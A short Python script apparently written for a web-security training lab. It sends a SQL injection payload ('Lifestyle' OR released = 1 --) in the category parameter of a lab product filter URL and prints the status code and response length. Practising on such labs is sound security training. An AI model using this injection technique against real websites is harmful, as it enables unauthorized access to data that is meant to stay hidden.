import requests

url = "https://0a8600d504e3f11a80df7bff00c400fe.web-security-academy.net/filter"
params = {
    "category": "Lifestyle' OR released = 1 --"
}

try:
    response = requests.get(url, params=params, timeout=10)
    print(f"Status Code: {response.status_code}")
    print(f"Number of characters in response: {len(response.text)}")
except Exception as e:
    print(f"Error occurred: {e}")